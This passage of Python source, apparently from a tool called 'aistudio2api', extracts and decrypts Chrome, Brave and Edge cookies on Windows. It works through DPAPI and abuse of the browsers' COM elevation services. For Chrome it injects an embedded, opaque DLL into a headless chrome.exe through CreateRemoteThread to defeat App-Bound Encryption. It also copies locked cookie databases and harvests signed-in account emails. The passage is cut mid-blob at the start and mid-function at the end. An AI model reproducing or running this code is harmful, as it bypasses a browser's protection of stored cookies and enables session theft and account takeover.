    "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"
)


def _ais_win_dpapi(blob: bytes) -> bytes:
    import ctypes
    from ctypes import wintypes

    class _BLOB(ctypes.Structure):
        _fields_ = [("cbData", wintypes.DWORD),
                    ("pbData", ctypes.POINTER(ctypes.c_char))]

    def _mk(data):
        buf = ctypes.create_string_buffer(data, len(data))
        return _BLOB(len(data),
                     ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))

    crypt32 = ctypes.WinDLL("crypt32", use_last_error=True)
    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    crypt32.CryptUnprotectData.argtypes = [
        ctypes.POINTER(_BLOB), ctypes.c_void_p, ctypes.c_void_p,
        ctypes.c_void_p, ctypes.c_void_p, wintypes.DWORD,
        ctypes.POINTER(_BLOB)]
    crypt32.CryptUnprotectData.restype = wintypes.BOOL
    kernel32.LocalFree.argtypes = [wintypes.HLOCAL]
    kernel32.LocalFree.restype = wintypes.HLOCAL

    src = _mk(blob)
    dst = _BLOB()
    if not crypt32.CryptUnprotectData(
            ctypes.byref(src), None, None, None, None, 0,
            ctypes.byref(dst)):
        raise OSError("DPAPI/CryptUnprotectData ناموفق")
    try:
        return ctypes.string_at(dst.pbData, dst.cbData)
    finally:
        kernel32.LocalFree(dst.pbData)


def _ais_aes_gcm_decrypt(key: bytes, nonce: bytes, ct_tag: bytes) -> bytes:
    try:
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        return AESGCM(key).decrypt(nonce, ct_tag, None)
    except ImportError:
        pass
    for mod in ("Cryptodome.Cipher.AES", "Crypto.Cipher.AES"):
        try:
            AES = __import__(mod, fromlist=["AES"])
            return AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(
                ct_tag[:-16], ct_tag[-16:])
        except ImportError:
            continue
    raise RuntimeError("کتابخانهٔ cryptography یا pycryptodome نصب نیست")





_AIS_ELEVATORS = {
    "Chrome": ("{708860E0-F641-4611-8895-7D867DD3675B}",
               ("{1BF5208B-295F-4992-B5F4-3A9BB6494838}", 5),
               ("{463ABECF-410D-407F-8AF5-0DF35A005CC8}", 5)),
    "Brave": ("{576B31AF-6369-4B6B-8560-E4B203A97A8B}",
              ("{1BF5208B-295F-4992-B5F4-3A9BB6494838}", 5),
              ("{F396861E-0C8E-4C71-8256-2FAE6D759CE9}", 5)),
    "Edge": ("{1FCBE96C-1697-43AF-9140-2897C7C69767}",
             ("{8F7B6792-784D-4047-845D-1782EFBEF205}", 8),
             ("{C9C2B807-7731-4F34-81B7-44FF7779522B}", 8)),
}


def _ais_find_chrome_exe_win() -> str:
    try:
        import winreg
        for hive in (winreg.HKEY_CURRENT_USER, winreg.HKEY_LOCAL_MACHINE):
            try:
                with winreg.OpenKey(
                        hive,
                        r"SOFTWARE\Microsoft\Windows\CurrentVersion"
                        r"\App Paths\chrome.exe") as k:
                    val, _ = winreg.QueryValueEx(k, "")
                    p = str(val or "").strip().strip('"')
                    if p and os.path.isfile(p):
                        return p
            except OSError:
                pass
    except Exception:
        pass
    for env in ("PROGRAMFILES", "PROGRAMFILES(X86)", "LOCALAPPDATA"):
        root = os.environ.get(env, "")
        if not root:
            continue
        p = os.path.join(root, "Google", "Chrome", "Application", "chrome.exe")
        if os.path.isfile(p):
            return p
    return ""


def _ais_win_abe_chrome_key(cipher: bytes) -> bytes:
    if sys.maxsize <= 2 ** 32:
        raise OSError("تزریقِ v20 فقط روی پایتون ۶۴بیتی پشتیبانی می‌شود")
    chrome_exe = _ais_find_chrome_exe_win()
    if not chrome_exe:
        raise OSError("فایلِ chrome.exe پیدا نشد")
    import ctypes
    from ctypes import wintypes
    import shutil as _sh
    import tempfile
    import zlib

    raw_dll = zlib.decompress(base64.b64decode(_AIS_ABE_HELPER_ZLIB_B64))
    if hashlib.sha256(raw_dll).hexdigest() != _AIS_ABE_HELPER_SHA256:
        raise OSError("هشِ helper مطابقت ندارد")

    td = tempfile.mkdtemp(prefix="ais_abe_")
    try:
        dll_path = os.path.join(td, "abe_helper_amd64.dll")
        out_path = os.path.join(td, "abe_key.bin")
        prof_path = os.path.join(td, "profile")
        with open(dll_path, "wb") as f:
            f.write(raw_dll)

        k32 = ctypes.WinDLL("kernel32", use_last_error=True)

        class _STARTUPINFOW(ctypes.Structure):
            _fields_ = [
                ("cb", wintypes.DWORD), ("lpReserved", wintypes.LPWSTR),
                ("lpDesktop", wintypes.LPWSTR), ("lpTitle", wintypes.LPWSTR),
                ("dwX", wintypes.DWORD), ("dwY", wintypes.DWORD),
                ("dwXSize", wintypes.DWORD), ("dwYSize", wintypes.DWORD),
                ("dwXCountChars", wintypes.DWORD),
                ("dwYCountChars", wintypes.DWORD),
                ("dwFillAttribute", wintypes.DWORD),
                ("dwFlags", wintypes.DWORD),
                ("wShowWindow", wintypes.WORD),
                ("cbReserved2", wintypes.WORD),
                ("lpReserved2", ctypes.POINTER(ctypes.c_byte)),
                ("hStdInput", wintypes.HANDLE),
                ("hStdOutput", wintypes.HANDLE),
                ("hStdError", wintypes.HANDLE),
            ]

        class _PROCESS_INFORMATION(ctypes.Structure):
            _fields_ = [
                ("hProcess", wintypes.HANDLE),
                ("hThread", wintypes.HANDLE),
                ("dwProcessId", wintypes.DWORD),
                ("dwThreadId", wintypes.DWORD),
            ]

        k32.CreateProcessW.argtypes = [
            wintypes.LPCWSTR, wintypes.LPWSTR, ctypes.c_void_p,
            ctypes.c_void_p, wintypes.BOOL, wintypes.DWORD,
            ctypes.c_void_p, wintypes.LPCWSTR,
            ctypes.POINTER(_STARTUPINFOW),
            ctypes.POINTER(_PROCESS_INFORMATION),
        ]
        k32.CreateProcessW.restype = wintypes.BOOL
        k32.ResumeThread.argtypes = [wintypes.HANDLE]
        k32.ResumeThread.restype = wintypes.DWORD
        k32.VirtualAllocEx.argtypes = [
            wintypes.HANDLE, ctypes.c_void_p, ctypes.c_size_t,
            wintypes.DWORD, wintypes.DWORD,
        ]
        k32.VirtualAllocEx.restype = ctypes.c_void_p
        k32.WriteProcessMemory.argtypes = [
            wintypes.HANDLE, ctypes.c_void_p, ctypes.c_void_p,
            ctypes.c_size_t, ctypes.POINTER(ctypes.c_size_t),
        ]
        k32.WriteProcessMemory.restype = wintypes.BOOL
        k32.CreateRemoteThread.argtypes = [
            wintypes.HANDLE, ctypes.c_void_p, ctypes.c_size_t,
            ctypes.c_void_p, ctypes.c_void_p, wintypes.DWORD,
            ctypes.POINTER(wintypes.DWORD),
        ]
        k32.CreateRemoteThread.restype = wintypes.HANDLE
        k32.GetProcAddress.argtypes = [wintypes.HMODULE, ctypes.c_char_p]
        k32.GetProcAddress.restype = ctypes.c_void_p
        k32.GetModuleHandleW.argtypes = [wintypes.LPCWSTR]
        k32.GetModuleHandleW.restype = wintypes.HMODULE
        k32.WaitForSingleObject.argtypes = [wintypes.HANDLE, wintypes.DWORD]
        k32.WaitForSingleObject.restype = wintypes.DWORD
        k32.TerminateProcess.argtypes = [wintypes.HANDLE, wintypes.UINT]
        k32.TerminateProcess.restype = wintypes.BOOL
        k32.CloseHandle.argtypes = [wintypes.HANDLE]
        k32.CloseHandle.restype = wintypes.BOOL

        si = _STARTUPINFOW()
        si.cb = ctypes.sizeof(si)
        si.dwFlags = 0x00000001
        si.wShowWindow = 0
        pi = _PROCESS_INFORMATION()

        env = dict(os.environ)
        env["AISTUDIO2API_ABE_INPUT"] = base64.b64encode(cipher).decode("ascii")
        env["AISTUDIO2API_ABE_OUTPUT"] = out_path
        nul = chr(0)
        env_buf = ctypes.create_unicode_buffer(
            nul.join(f"{k}={v}" for k, v in env.items()) + nul + nul)
        cmd = (
            f'"{chrome_exe}" --user-data-dir="{prof_path}" '
            "--no-first-run --no-default-browser-check "
            "--disable-background-networking --disable-component-update "
            "--disable-default-apps --disable-extensions --disable-sync "
            "--disable-gpu --headless=new about:blank"
        )

        flags = 0x00000004 | 0x00000400 | 0x08000000
        if not k32.CreateProcessW(
                chrome_exe, cmd, None, None, False, flags,
                env_buf, None, ctypes.byref(si), ctypes.byref(pi)):
            raise OSError("اجرای chrome.exe ناموفق (%d)" % ctypes.get_last_error())
        try:
            k32.ResumeThread(pi.hThread)
            dll_u16 = (dll_path + nul).encode("utf-16-le")
            remote = k32.VirtualAllocEx(
                pi.hProcess, None, len(dll_u16), 0x3000, 0x04)
            if not remote:
                raise OSError("VirtualAllocEx ناموفق")
            written = ctypes.c_size_t(0)
            if not k32.WriteProcessMemory(
                    pi.hProcess, remote, dll_u16, len(dll_u16),
                    ctypes.byref(written)):
                raise OSError("WriteProcessMemory ناموفق")
            load_lib = k32.GetProcAddress(
                k32.GetModuleHandleW("kernel32.dll"), b"LoadLibraryW")
            rt = k32.CreateRemoteThread(
                pi.hProcess, None, 0, load_lib, remote, 0, None)
            if not rt:
                raise OSError("CreateRemoteThread ناموفق")
            k32.WaitForSingleObject(rt, 10000)
            k32.CloseHandle(rt)
            deadline = time.time() + 15.0
            while time.time() < deadline:
                if os.path.isfile(out_path):
                    with open(out_path, "rb") as f:
                        data = f.read()
                    if len(data) == 32 and not data.startswith(b"ERR "):
                        return data
                    if data:
                        raise OSError("helper: " + data.decode("utf-8", "replace")[:80])
                time.sleep(0.08)
            raise OSError("مهلتِ helper تمام شد")
        finally:
            try:
                k32.TerminateProcess(pi.hProcess, 0)
                k32.WaitForSingleObject(pi.hProcess, 3000)
            except Exception:
                pass
            try:
                k32.CloseHandle(pi.hThread)
                k32.CloseHandle(pi.hProcess)
            except Exception:
                pass
    finally:
        _sh.rmtree(td, ignore_errors=True)


def _ais_win_com_elevator(clsid_str, iid_str, slot, cipher):
    import ctypes
    from ctypes import wintypes
    import uuid as _uuid

    class _GUID(ctypes.Structure):
        _fields_ = [("Data1", ctypes.c_ulong),
                    ("Data2", ctypes.c_ushort),
                    ("Data3", ctypes.c_ushort),
                    ("Data4", ctypes.c_ubyte * 8)]

    def _guid(s):
        return _GUID.from_buffer_copy(_uuid.UUID(s).bytes_le)

    ole32 = ctypes.WinDLL("ole32")
    oleaut32 = ctypes.WinDLL("oleaut32")
    ole32.CoInitializeEx.argtypes = [ctypes.c_void_p, wintypes.DWORD]
    ole32.CoInitializeEx.restype = ctypes.c_long
    com_init = False
    try:
        hr_ci = ole32.CoInitializeEx(None, 2)
        com_init = hr_ci in (0, 1)
    except Exception:
        pass
    clsid = _guid(clsid_str)
    iid = _guid(iid_str)
    ptr = ctypes.c_void_p()
    ole32.CoCreateInstance.argtypes = [
        ctypes.POINTER(_GUID), ctypes.c_void_p, ctypes.c_ulong,
        ctypes.POINTER(_GUID), ctypes.POINTER(ctypes.c_void_p)]
    ole32.CoCreateInstance.restype = ctypes.c_long
    hr = ole32.CoCreateInstance(
        ctypes.byref(clsid), None, 4, ctypes.byref(iid), ctypes.byref(ptr))
    if hr != 0 or not ptr.value:
        if com_init:
            try:
                ole32.CoUninitialize()
            except Exception:
                pass
        raise OSError("سرویسِ Elevation در دسترس نیست (0x%08X)"
                      % (hr & 0xFFFFFFFF))
    try:
        ole32.CoSetProxyBlanket.argtypes = [
            ctypes.c_void_p, ctypes.c_ulong, ctypes.c_ulong,
            ctypes.c_void_p, ctypes.c_ulong, ctypes.c_ulong,
            ctypes.c_void_p, ctypes.c_ulong]
        ole32.CoSetProxyBlanket(ptr, 0xFFFFFFFF, 0, None, 4, 3, None, 0x40)
        oleaut32.SysAllocStringByteLen.argtypes = [
            ctypes.c_char_p, ctypes.c_uint]
        oleaut32.SysAllocStringByteLen.restype = ctypes.c_void_p
        oleaut32.SysStringByteLen.argtypes = [ctypes.c_void_p]
        oleaut32.SysStringByteLen.restype = ctypes.c_uint
        oleaut32.SysFreeString.argtypes = [ctypes.c_void_p]
        in_bstr = oleaut32.SysAllocStringByteLen(cipher, len(cipher))
        out_bstr = ctypes.c_void_p()
        com_err = ctypes.c_ulong()
        vtbl_addr = ctypes.cast(
            ptr.value, ctypes.POINTER(ctypes.c_void_p)).contents.value
        vtable = (ctypes.c_void_p * 16).from_address(vtbl_addr)
        decrypt = ctypes.WINFUNCTYPE(
            ctypes.c_long, ctypes.c_void_p, ctypes.c_void_p,
            ctypes.POINTER(ctypes.c_void_p),
            ctypes.POINTER(ctypes.c_ulong))(vtable[slot])
        hr = decrypt(ptr.value, in_bstr, ctypes.byref(out_bstr),
                     ctypes.byref(com_err))
        if hr != 0:
            oleaut32.SysFreeString(in_bstr)
            raise OSError("DecryptData ناموفق (0x%08X)"
                          % (hr & 0xFFFFFFFF))
        if not out_bstr.value:
            oleaut32.SysFreeString(in_bstr)
            raise OSError("DecryptData خروجیِ خالی")
        n = oleaut32.SysStringByteLen(out_bstr)
        out = ctypes.string_at(out_bstr.value, n)
        oleaut32.SysFreeString(in_bstr)
        oleaut32.SysFreeString(out_bstr)
        return out
    finally:
        try:
            vtbl_addr = ctypes.cast(
                ptr.value, ctypes.POINTER(ctypes.c_void_p)).contents.value
            vtable = (ctypes.c_void_p * 16).from_address(vtbl_addr)
            rel = ctypes.WINFUNCTYPE(
                ctypes.c_ulong, ctypes.c_void_p)(vtable[2])
            rel(ptr.value)
        except Exception:
            pass
        if com_init:
            try:
                ole32.CoUninitialize()
            except Exception:
                pass


def _ais_chromium_keys_win(user_data: str, label: str = "") -> list:
    import base64 as _b64
    p = os.path.join(user_data, "Local State")
    with open(p, "r", encoding="utf-8") as f:
        st = json.load(f)
    oc = st.get("os_crypt") or {}
    keys = []
    abe_err = None
    abe = oc.get("app_bound_encrypted_key", "")
    if abe:
        raw = _b64.b64decode(abe)
        if raw[:4] == b"APPB":
            if label == "Chrome":
                try:
                    k = _ais_win_abe_chrome_key(raw[4:])
                    if len(k) >= 32:
                        keys.append(k[:32])
                except OSError as e:
                    abe_err = e
            if not keys:
                conf = _AIS_ELEVATORS.get(label)
                if conf:
                    clsid = conf[0]
                    for iid_str, slot in conf[1:]:
                        try:
                            key = _ais_win_com_elevator(
                                clsid, iid_str, slot, raw[4:])
                            if len(key) >= 32:
                                keys.append(key[:32])
                                break
                        except OSError as e:
                            if abe_err is None:
                                abe_err = e
    enc = oc.get("encrypted_key", "")
    if enc:
        raw = _b64.b64decode(enc)
        if raw[:5] == b"DPAPI":
            try:
                keys.append(_ais_win_dpapi(raw[5:]))
            except OSError:
                pass
        elif raw and raw not in keys:
            keys.append(raw)
    if not keys:
        if abe_err is not None:
            raise OSError("v20: %s" % str(abe_err)[:80])
        raise OSError("هیچ کلیدی در Local State نیست")
    return keys


def _ais_dec_win(value: bytes, key: bytes, host_key: str = "",
                 strip_v20_hash: bool = True) -> str:



    if value[:3] in (b"v10", b"v11", b"v20"):
        plain = _ais_aes_gcm_decrypt(key, value[3:15], value[15:])
        if value[:3] == b"v20" and strip_v20_hash and len(plain) > 32:
            if host_key:
                h = hashlib.sha256(host_key.encode("utf-8")).digest()
                if plain[:32] == h:
                    plain = plain[32:]
            else:
                plain = plain[32:]
        return plain.decode("utf-8", "replace")
    return value.decode("utf-8", "replace")


def _ais_copy_sqlite(src: str, dst: str) -> bool:
    import shutil as _sh
    if not os.path.isfile(src):
        return False
    try:
        _sh.copyfile(src, dst)
        copied = True
    except Exception:
        copied = False
    if not copied and os.name == "nt":
        try:
            import ctypes
            from ctypes import wintypes
            k32 = ctypes.WinDLL("kernel32", use_last_error=True)
            k32.CreateFileW.argtypes = [
                wintypes.LPCWSTR, wintypes.DWORD, wintypes.DWORD,
                ctypes.c_void_p, wintypes.DWORD, wintypes.DWORD,
                wintypes.HANDLE]
            k32.CreateFileW.restype = wintypes.HANDLE
            k32.ReadFile.argtypes = [
                wintypes.HANDLE, ctypes.c_void_p, wintypes.DWORD,
                ctypes.POINTER(wintypes.DWORD), ctypes.c_void_p]
            k32.ReadFile.restype = wintypes.BOOL
            k32.CloseHandle.argtypes = [wintypes.HANDLE]
            k32.CloseHandle.restype = wintypes.BOOL
            h = k32.CreateFileW(
                src, 0x80000000, 0x07, None, 3, 0x08000000, None)
            invalid = ctypes.c_void_p(-1).value
            if h and h != invalid:
                try:
                    buf = ctypes.create_string_buffer(65536)
                    rd = wintypes.DWORD(0)
                    with open(dst, "wb") as out_f:
                        while k32.ReadFile(
                                h, buf, 65536, ctypes.byref(rd), None):
                            if rd.value == 0:
                                break
                            out_f.write(buf.raw[:rd.value])
                    copied = True
                finally:
                    k32.CloseHandle(h)
        except Exception:
            pass
    if not copied:
        return False
    for suffix in ("-wal", "-shm"):
        if os.path.isfile(src + suffix):
            try:
                _sh.copyfile(src + suffix, dst + suffix)
            except Exception:
                pass
    return True


def _ais_natural_key(name: str):
    parts = re.split(r"(\d+)", str(name or "").lower())
    return [(0, int(p)) if p.isdigit() else (1, p) for p in parts if p]


def _ais_chromium_dbs(user_data: str) -> list:
    import glob as _glob
    if not os.path.isdir(user_data):
        return []
    dbs = []
    for pat in (os.path.join(user_data, "*", "Network", "Cookies"),
                os.path.join(user_data, "*", "Cookies")):
        for p in sorted(_glob.glob(pat), key=_ais_natural_key):
            if os.path.isfile(p) and p not in dbs:
                dbs.append(p)
    return dbs


def _ais_chromium_profile_meta(pdir: str) -> tuple:
    prefs = os.path.join(pdir, "Preferences")
    accounts = []
    langs = ""
    if not os.path.isfile(prefs):
        return accounts, langs
    try:
        with open(prefs, "r", encoding="utf-8") as f:
            st = json.load(f)
        accs = st.get("account_info")
        if isinstance(accs, list):
            seen_g = set()
            for a in accs:
                if not isinstance(a, dict):
                    continue
                gaia = str(a.get("gaia") or "").strip()
                em = str(a.get("email") or "").strip()
                if gaia and gaia not in seen_g:
                    seen_g.add(gaia)
                    accounts.append((gaia, em))
                elif "@" in em and not gaia:
                    accounts.append(("", em))
        intl = st.get("intl") or {}
        if isinstance(intl, dict):
            langs = str(intl.get("accept_languages")
                        or intl.get("selected_languages") or "").strip()
    except Exception:
        pass
    return accounts, langs


def _ais_chromium_emails(user_data: str) -> dict:
    out = {}
    try:
        entries = os.listdir(user_data)
    except Exception:
        return out
    for prof in entries:
        accs, _langs = _ais_chromium_profile_meta(
            os.path.join(user_data, prof))
        for _gaia, em in accs:
            if "@" in em:
                out[prof] = em
                break
    return out



def _ais_accept_lang_header(langs: str) -> str:
    items = [x.strip() for x in str(langs or "").split(",") if x.strip()]
    if not items:
        return "en-US,en;q=0.9"
    expanded = []
    for idx, lang in enumerate(items):
        if lang not in expanded:
            expanded.append(lang)
        base = lang.split("-", 1)[0].strip()
        if base in ("x", "i", ""):
            continue
        nxt = items[idx + 1].split("-", 1)[0].strip() if idx + 1 < len(items) else ""
        if nxt != base and base not in expanded:
            expanded.append(base)
    parts = [expanded[0]]
    q = 9
    for lang in expanded[1:]:
        parts.append(f"{lang};q=0.{q}")
        if q > 1:
            q -= 1
    return ",".join(parts)


def _ais_hpke_open(sk_r, enc_ct_b64url: str) -> str:
    import hmac
    import struct
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import x25519
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM

    def _hkdf_ext(salt: bytes, ikm: bytes) -> bytes:
        return hmac.new(salt or (b"\x00" * 32), ikm, hashlib.sha256).digest()

    def _hkdf_exp(prk: bytes, info: bytes, length: int) -> bytes:
        t = b""
        okm = b""
        i = 1
        while len(okm) < length:
            t = hmac.new(prk, t + info + bytes([i]), hashlib.sha256).digest()
            okm += t
            i += 1
        return okm[:length]

    def _lbl_ext(salt: bytes, label: bytes, ikm: bytes, suite: bytes) -> bytes:
        return _hkdf_ext(salt, b"HPKE-v1" + suite + label + ikm)

    def _lbl_exp(prk: bytes, label: bytes, info: bytes, n: int, suite: bytes) -> bytes:
        return _hkdf_exp(
            prk, struct.pack(">H", n) + b"HPKE-v1" + suite + label + info, n)

    s = str(enc_ct_b64url or "").strip()
    blob = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
    enc, ct = blob[:32], blob[32:]
    pk_r = sk_r.public_key().public_bytes(
        serialization.Encoding.Raw, serialization.PublicFormat.Raw)
    dh = sk_r.exchange(x25519.X25519PublicKey.from_public_bytes(enc))
    suite_kem = b"KEM" + struct.pack(">H", 0x0020)
    eae_prk = _lbl_ext(b"", b"eae_prk", dh, suite_kem)
    shared = _lbl_exp(eae_prk, b"shared_secret", enc + pk_r, 32, suite_kem)
    suite_hpke = b"HPKE" + struct.pack(">HHH", 0x0020, 0x0001, 0x0001)
    psk_h = _lbl_ext(b"", b"psk_id_hash", b"", suite_hpke)
